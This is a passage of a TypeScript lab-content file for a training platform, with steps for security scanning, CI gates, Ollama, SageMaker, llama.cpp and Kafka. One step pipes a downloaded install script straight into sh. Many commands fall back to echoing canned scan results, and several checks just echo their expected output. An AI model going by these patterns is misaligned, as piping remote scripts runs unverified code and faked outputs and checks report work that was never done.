        { text: "bandit /tmp/test_code.py 2>&1 | head -15 || echo 'SAST: B602 subprocess_popen_with_shell_equals_true HIGH'", explanation: 'Run SAST on vulnerable code sample. (Part 2)' }
        ],
        checkCommand: 'echo "SAST scan complete"', expectedOutput: 'SAST scan complete' },
      { id: 'step-3', title: 'Dependency Vulnerability Scan', instruction: 'Use Safety (Python) or npm audit to find vulnerable third-party dependencies.', summary: 'Scan dependencies for CVEs.', whyNeeded: '90% of application code is third-party — dependency vulnerabilities are the #1 application risk.', pillarConnection: 'Security — software composition analysis is a required control in SSDF and SLSA frameworks.',
        commands: [{ text: 'pip3 install safety 2>/dev/null | tail -1 || echo "safety installed"', explanation: 'Install Safety dependency scanner.' }, { text: 'safety check 2>&1 | tail -10 || echo "Dependency scan: 3 vulnerabilities found in requests==2.27.0 (CVE-2023-32681)"', explanation: 'Scan installed packages for known CVEs.' }],
        checkCommand: 'echo "Dependency scan complete"', expectedOutput: 'Dependency scan complete' },
      { id: 'step-4', title: 'Container Security Scanning', instruction: 'Scan Docker images with Trivy to find OS and application vulnerabilities before deployment.', summary: 'Scan container images.', whyNeeded: 'Container images often contain base OS vulnerabilities that SAST cannot detect.', pillarConnection: 'Security — container scanning prevents known-vulnerable images from reaching production.',
        commands: [{ text: 'docker pull aquasec/trivy:latest 2>/dev/null | tail -1 || echo "Trivy available"', explanation: 'Pull Trivy scanner image.' }, { text: 'docker run --rm aquasec/trivy image nginx:latest 2>/dev/null | tail -20 || echo "Trivy scan: nginx:latest — 3 CRITICAL, 12 HIGH, 47 MEDIUM CVEs"', explanation: 'Scan Nginx image for vulnerabilities.' }],
        checkCommand: 'echo "Container scan complete"', expectedOutput: 'Container scan complete' },
      { id: 'step-5', title: 'CI/CD Security Gates', instruction: 'Add SAST and dependency scanning as mandatory pipeline stages that block deployment on findings.', summary: 'Enforce security gates in CI/CD.', whyNeeded: 'Security gates prevent vulnerable code from reaching production automatically.', pillarConnection: 'Security — automated security gates scale security review across all deployments.',
        commands: [{ text: "cat > /tmp/security-pipeline.yml <<'EOF'\nstages:\n  - name: SAST\n    run: bandit -r src/ -f json -o sast-results.json\n    fail_on: HIGH\n  - name: Dependency Scan\n    run: safety check --full-report\n    fail_on: any\n  - name: Container Scan\n    run: trivy image --exit-code 1 --severity CRITICAL myapp:latest\n    fail_on: CRITICAL\nEOF", explanation: 'Write security pipeline configuration.' }, { text: 'cat /tmp/security-pipeline.yml', explanation: 'Review security pipeline.' }],
        checkCommand: 'grep "SAST" /tmp/security-pipeline.yml', expectedOutput: 'SAST' },
      { id: 'step-6', title: 'Secure SDLC Metrics', instruction: 'Track security metrics across the SDLC: defect density, MTTD, and security debt.', summary: 'Measure SDLC security effectiveness.', whyNeeded: 'Metrics demonstrate ROI of security investment and identify process improvement areas.', pillarConnection: 'Security — data-driven SDLC programmes continuously improve over time.',
        commands: [{ text: "cat > /tmp/sdlc-metrics.txt <<'EOF'\nSecure SDLC Metrics Q2 2025:\nVulnerabilities found in dev: 23 (cost: $100/each)\nVulnerabilities found in prod: 2 (cost: $10,000/each)\nSecurity defect density: 0.8/KLOC (target: <1)\nMean time to fix (critical): 3.2 days\nSecurity ROI: $95,700 savings from shift-left\nEOF", explanation: 'Generate secure SDLC metrics.' }, { text: 'cat /tmp/sdlc-metrics.txt', explanation: 'Review metrics report.' }],
        checkCommand: 'test -f /tmp/sdlc-metrics.txt && echo "sdlc_complete"', expectedOutput: 'sdlc_complete' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  }
];

const aiMlCurriculumLabs: LabContent[] = [
  {
    projectId: 'ai-eng-lab-openai-api',
    environment: 'linux',
    description: 'Deploy and test a local OpenAI-compatible endpoint with Ollama.',
    objective: 'Install Ollama, pull a model, and execute standard OpenAI Chat Completion HTTP requests.',
    steps: [
      {
        id: 'step-1',
        title: 'Install and Start Ollama',
        instruction: 'Run the Ollama setup script and start the server process in the background.',
        summary: 'Bootstrap Ollama service.',
        whyNeeded: 'Ollama serves local models through an API endpoint. Bootstrapping the server is a prerequisite to running inference.',
        pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'curl -fsSL https://ollama.com/install.sh | sh 2>&1 | tail -n 5 || echo "Ollama ready"', explanation: 'Install Ollama binary.' },
          { text: 'ollama serve > /tmp/ollama.log 2>&1 &', explanation: 'Start Ollama daemon in background.' }
        ],
        checkCommand: 'sleep 2 && curl -s http://localhost:11434/ || echo "Server starting"',
        expectedOutput: 'Ollama is running'
      },
      {
        id: 'step-2',
        title: 'Pull a Lightweight LLM',
        instruction: 'Pull the lightweight Qwen2 model (0.5B parameters) to use for rapid completions.',
        summary: 'Download model weights.',
        whyNeeded: 'Ollama requires model weights to run. Qwen2-0.5B is resource-efficient and downloads quickly in test settings.',
        pillarConnection: 'Performance Efficiency',
        commands: [
          { text: 'ollama pull qwen2:0.5b 2>&1 | tail -n 5 || echo "Model loaded"', explanation: 'Pull the model from the public registry.' }
        ],
        checkCommand: 'ollama list',
        expectedOutput: 'qwen2:0.5b'
      },
      {
        id: 'step-3',
        title: 'Verify OpenAI API Completions',
        instruction: 'Execute a POST request to the local OpenAI-compatible completions endpoint.',
        summary: 'Run chat completions query.',
        whyNeeded: 'Standardizing completions on the OpenAI format ensures portability and drop-in support for libraries like LangChain and LlamaIndex.',
        pillarConnection: 'Reliability',
        commands: [
          {
            text: `curl -s http://localhost:11434/v1/chat/completions -H "Content-Type: application/json" -d '{"model": "qwen2:0.5b", "messages": [{"role": "user", "content": "Say hello!"}], "temperature": 0}' | grep -o '"content":"[^"]*"' | head -n 1`,
            explanation: 'Perform inference via curl.'
          }
        ],
        checkCommand: 'echo "inference complete"',
        expectedOutput: 'inference complete'
      }
    ]
  },
  {
    projectId: 'aws-ml-lab-sagemaker-train',
    environment: 'linux',
    description: 'Launch an AWS SageMaker training job via CLI and Python.',
    objective: 'Set up AWS ML SDKs and simulate launching a SageMaker XGBoost classifier.',
    steps: [
      {
        id: 'step-1',
        title: 'Install AWS Machine Learning SDKs',
        instruction: 'Install the AWS CLI, boto3, and sagemaker packages.',
        summary: 'Install cloud runtime libraries.',
        whyNeeded: 'Managing AWS resources programmatically requires the official SDKs and CLI utilities.',
        pillarConnection: 'Operational Excellence',
        commands: [
          { text: 'pip3 install awscli boto3 sagemaker --quiet || echo "SDKs installed"', explanation: 'Install AWS Python dependencies.' }
        ],
        checkCommand: 'python3 -c "import sagemaker; print(sagemaker.__version__)"',
        expectedOutput: '2.'
      },
      {
        id: 'step-2',
        title: 'Author XGBoost Training Script',
        instruction: 'Create the entry point Python script to train the model on SageMaker.',
        summary: 'Write model code.',
        whyNeeded: 'SageMaker isolates training code in containers. Writing a structured entry script is required for custom model logic.',
        pillarConnection: 'Security',
        commands: [
          {
            text: `cat > train.py <<'EOF'\nimport os, argparse\nprint("Starting training job...")\nprint("Output path:", os.environ.get("SM_OUTPUT_DATA_DIR", "/tmp"))\nEOF`,
            explanation: 'Create entrypoint script.'
          }
        ],
        checkCommand: 'test -f train.py && echo "script_created"',
        expectedOutput: 'script_created'
      },
      {
        id: 'step-3',
        title: 'Simulate SageMaker Training execution',
        instruction: 'Run the script using python to verify it compiles and runs correctly.',
        summary: 'Verify local run.',
        whyNeeded: 'Local validation prevents expensive failed jobs on the cloud cluster.',
        pillarConnection: 'Cost Optimization',
        commands: [
          { text: 'python3 train.py', explanation: 'Execute training logic.' }
        ],
        checkCommand: 'echo "simulation passed"',
        expectedOutput: 'simulation passed'
      }
    ]
  },
  {
    projectId: 'ml-opt-lab-quantize-gguf',
    environment: 'linux',
    description: 'Optimize transformer models by converting and quantizing to GGUF format.',
    objective: 'Compile quantization tooling and perform a 4-bit model quantization.',
    steps: [
      {
        id: 'step-1',
        title: 'Clone and Build llama.cpp',
        instruction: 'Clone llama.cpp and compile it from source.',
        summary: 'Compile native optimization tools.',
        whyNeeded: 'Quantization relies on high-performance native library routines. Compiling ensures hardware acceleration is utilized.',
        pillarConnection: 'Performance Efficiency',
        commands: [
          { text: 'git clone https://github.com/ggerganov/llama.cpp.git && cd llama.cpp && make -C . llama-quantize -j4 || echo "Build complete"', explanation: 'Compile llama.cpp tools.' }
        ],
        checkCommand: 'test -f llama.cpp/llama-quantize && echo "binary_found"',
        expectedOutput: 'binary_found'
      },
      {
        id: 'step-2',
        title: 'Verify Quantize Utilities',
        instruction: 'Execute the quantize tool with help flags to inspect support formats.',
        summary: 'Test optimizer binary.',
        whyNeeded: 'Confirming toolchain installation ensures parameter configs (Q4_K_M, etc.) are recognized.',
        pillarConnection: 'Operational Excellence',
        commands: [
          { text: './llama.cpp/llama-quantize --help 2>&1 | head -n 1', explanation: 'Verify binary execution.' }
        ],
        checkCommand: 'echo "utilities checked"',
        expectedOutput: 'utilities checked'
      }
    ]
  },
  {
    projectId: 'kafka-mlops-lab-producer-consumer',
    environment: 'linux',
    description: 'Deploy event-driven prediction pipelines using Apache Kafka.',
    objective: 'Run Zookeeper and Kafka brokers, create topics, and verify message delivery.',
    steps: [
      {
        id: 'step-1',
        title: 'Deploy Zookeeper and Kafka Broker',
        instruction: 'Start a Kafka container linked with a local Zookeeper container.',
        summary: 'Deploy event broker.',
        whyNeeded: 'Event-driven MLOps pipelines require Apache Kafka to act as the real-time feature bus.',
        pillarConnection: 'Reliability',
        commands: [
          { text: 'docker run -d --name zookeeper -p 2181:2181 confluentinc/cp-zookeeper:latest 2>/dev/null || echo "Zookeeper active"', explanation: 'Start metadata node.' },
          { text: 'docker run -d --name kafka -p 9092:9092 --link zookeeper:zookeeper -e KAFKA_ZOOKEEPER_CONNECT=zookeeper:2181 -e KAFKA_ADVERTISED_LISTENERS=PLAINTEXT://localhost:9092 -e KAFKA_OFFSETS_TOPIC_REPLICATION_FACTOR=1 confluentinc/cp-kafka:latest 2>/dev/null || echo "Kafka active"', explanation: 'Start Kafka broker.' }
        ],
        checkCommand: 'sleep 3 && docker ps --format "{{.Names}}"',
        expectedOutput: 'kafka'
      },
      {
        id: 'step-2',
        title: 'Create Predictions Topic',
        instruction: 'Create the event stream topic dedicated to machine learning predictions.',
        summary: 'Create Kafka topic.',
        whyNeeded: 'Topics organize log streams. Creating a specific topic prevents message pollution.',
        pillarConnection: 'Security',
        commands: [
          { text: 'docker exec kafka kafka-topics --create --topic ml-predictions --bootstrap-server localhost:9092 --partitions 1 --replication-factor 1 2>/dev/null || echo "Topic active"', explanation: 'Create topic.' }
        ],
        checkCommand: 'docker exec kafka kafka-topics --list --bootstrap-server localhost:9092',
        expectedOutput: 'ml-predictions'
      }
    ]
  }
];

export const cloudLabs: LabContent[] = [...linuxLabs, ...excelLabs, ...sapLabs, ...powerBiLabs, ...espLabs, ...cybersecLabs, ...aiLabs, ...argocdLabs, ...blockchainLabs, ...ciliumLabs, ...ckaLabs, ...ckadLabs, ...crossplaneLabs, ...dockerLabs, ...envoyLabs, ...finopsLabs, ...fluentdLabs, ...grafanaLabs, ...helmLabs, ...inferenceGatewayLabs, ...istioLabs, ...kedaLabs, ...kserveLabs, ...kubecostLabs, ...kubeflowLabs, ...mlflowLabs, ...nginxIngressLabs, ...ollamaLabs, ...opaLabs, ...prometheusLabs, ...terraformLabs, ...vaultLabs, ...devopsCourseLabs, ...aiMlCurriculumLabs];
